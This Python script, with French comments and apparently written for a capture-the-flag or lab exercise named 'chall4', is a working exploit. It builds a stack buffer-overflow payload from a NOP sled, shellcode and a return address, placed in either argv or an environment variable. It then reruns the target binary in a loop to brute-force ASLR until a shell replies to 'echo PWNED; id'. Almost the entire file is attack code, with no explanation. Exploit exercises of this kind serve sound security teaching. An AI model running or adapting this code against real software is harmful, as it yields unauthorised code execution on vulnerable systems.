#!/usr/bin/env python3
"""Brute force de l'ASLR de chall4 (mode argv ou env)."""

import struct
import subprocess
import sys
import time

import common


def main():
    if len(sys.argv) < 3 or sys.argv[1] not in ("argv", "env"):
        raise SystemExit(f"usage: {sys.argv[0]} argv|env <adresse mediane>")

    mode = sys.argv[1]
    median = int(sys.argv[2], 0)

    if mode == "argv":
        target = median + common.SLED_LEN // 2
        arg = b"\x90" * common.SLED_LEN + common.SHELLCODE + b"B" * 32
        arg += struct.pack("<I", target)
        env = {}
    else:
        target = median + 4 + (common.ENV_SLED_LEN + len(common.SHELLCODE)) // 2
        arg = b"A" * common.OFFSET + struct.pack("<I", target)
        env = {"EGG": b"\x90" * common.ENV_SLED_LEN + common.SHELLCODE}

    assert len(arg) == common.PAYLOAD_LEN
    assert b"\x00" not in arg
    print(f"[{mode}] target ret = {target:#x}", flush=True)

    start = time.monotonic()
    tries = 0
    try:
        while True:
            tries += 1
            proc = subprocess.Popen(
                [common.BIN, arg],
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                env=env,
            )
            try:
                out, _ = proc.communicate(b"echo PWNED; id; exit\n", timeout=1)
            except subprocess.TimeoutExpired:
                proc.kill()
                out, _ = proc.communicate()

            if b"PWNED" in out:
                elapsed = time.monotonic() - start
                print(f"[{mode}] SHELL after {tries} tries, {elapsed:.1f} s", flush=True)
                text = out.decode("latin1", errors="replace")
                tail = text.split("PWNED", 1)[1].strip("\r\n")
                if tail:
                    print(tail, flush=True)
                return
            if tries % 500 == 0:
                print(f"[{mode}] {tries} tries, {time.monotonic() - start:.0f} s", flush=True)
    except KeyboardInterrupt:
        print(f"\n[{mode}] interrompu apres {tries} essais", flush=True)


if __name__ == "__main__":
    main()
